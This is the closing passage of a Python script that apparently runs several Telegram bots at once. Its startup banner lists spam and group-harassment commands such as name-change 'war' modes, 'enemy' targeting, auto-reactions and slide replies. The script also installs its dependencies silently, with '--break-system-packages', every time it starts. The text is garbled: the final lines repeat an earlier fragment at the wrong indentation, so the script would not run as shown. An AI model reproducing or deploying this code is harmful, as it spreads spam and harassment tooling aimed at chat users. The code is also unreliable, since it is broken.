        all_bot_instances.append(app.bot)

    print(f"🎯 {len(all_bot_instances)} bots online")
    print(f"💦 NC:    +randnc +burnc +ohyesnc +aahnc +Horneync +purenc +stealthnc")
    print(f"💦 Enemy: /ncdel /ncwar /stopncwar")
    print(f"💦 Chat:  /mute /restrict /unrestrict /gclist /leave")
    print(f"💦 React: +autoreact +heartreact +boomreact +customreact /stopreact")
    print(f"💦 Song:  +song <name>")
    print(f"💦 Slide: +slidereply /stopslidereply")
    print(f"💦 Menu:  /setmenuphoto /setmenuvideo /clearmenu")

    await _connect_pyro_from_saved()

    try:
        await asyncio.Event().wait()
    finally:
        for app in apps:
            try:
                await app.stop()
                await app.shutdown()
            except Exception:
                pass


def _auto_install_modules():
    """Auto-install all required modules on startup."""
    import subprocess, sys
    required = [
        "python-telegram-bot[all]",
        "pyrogram",
        "tgcrypto",
    ]
    print("📦 Checking/installing required modules...")
    for pkg in required:
        try:
            subprocess.check_call(
                [sys.executable, "-m", "pip", "install", "--quiet", "--upgrade",
                 "--break-system-packages", pkg],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            print(f"  ✅ {pkg}")
        except Exception as e:
            print(f"  ⚠️  {pkg}: {e}")
    print("📦 Module check done.\n")

if __name__ == "__main__":
    _auto_install_modules()
    try:
        asyncio.run(run_bots())
    except KeyboardInterrupt:
        pass

    print(f"  ⚠️  {pkg}: {e}")
    print("📦 Module check done.\n")

if __name__ == "__main__":
    _auto_install_modules()
    try:
        asyncio.run(run_bots())
    except KeyboardInterrupt:
        pass
